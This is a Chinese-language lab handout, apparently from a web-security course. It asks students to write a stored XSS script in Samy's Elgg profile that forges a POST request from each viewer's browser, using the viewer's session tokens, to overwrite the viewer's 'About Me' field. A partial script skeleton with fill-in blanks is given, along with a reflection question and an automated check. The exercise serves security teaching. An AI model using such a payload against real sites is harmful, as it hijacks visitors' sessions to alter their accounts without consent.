现在，Samy 个人资料里的脚本要修改每个查看者的“About Me”字段。和任务 4 一样，它从查看者的浏览器伪造请求，暂时还不自己传播；任务 6 会让它自我传播。

1. 弄清楚用户在 Elgg 里怎样编辑自己的个人资料。打开 Network 工具，编辑并保存你的个人资料，读一读保存时发出的 HTTP POST 请求。
2. 写一个脚本，从查看者的浏览器发出同样的请求。可以从这个框架开始：

   ```html
   <script type="text/javascript">
   window.onload = function(){
     //JavaScript code to access user name, user guid, Time Stamp __elgg_ts
     //and Security Token __elgg_token
     var userName="&name="+elgg.session.user.name;
     var guid="&guid="+elgg.session.user.guid;
     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
     var token="&__elgg_token="+elgg.security.token.__elgg_token;

     //Construct the content of your url.
     var content=...;     //FILL IN

     var samyGuid=...;    //FILL IN

     var sendurl=...;     //FILL IN

     if(elgg.session.user.guid!=samyGuid)           // ①
     {
        //Create and send Ajax request to modify profile
        var Ajax=null;
        Ajax=new XMLHttpRequest();
        Ajax.open("POST", sendurl, true);
        Ajax.setRequestHeader("Content-Type",
                              "application/x-www-form-urlencoded");
        Ajax.send(content);
     }
   }
   </script>
   ```

3. 和任务 4 一样，用 Text 模式把你的脚本放进 Samy 个人资料的“About Me”字段。

> **Questions:**
>
> - **思考题 3：** 脚本为什么需要第 ① 行？删掉这一行，再做一次攻击，会发生什么？为什么？

> **Check:** 检查先清空 Alice 的个人资料（清空每个字段，显示名改回 Alice，她的个人资料页上不留小组件或留言板帖子）。然后在你 Firefox 的隐藏标签页里以 Alice 登录，打开 Samy 的个人资料。之后她的个人资料变了，是那次访问改的，而 Samy 自己的个人资料没变，就通过。检查运行时不要使用 Elgg：如果这期间有别人用了它，检查就无法判断自己的访问做了什么，会失败。
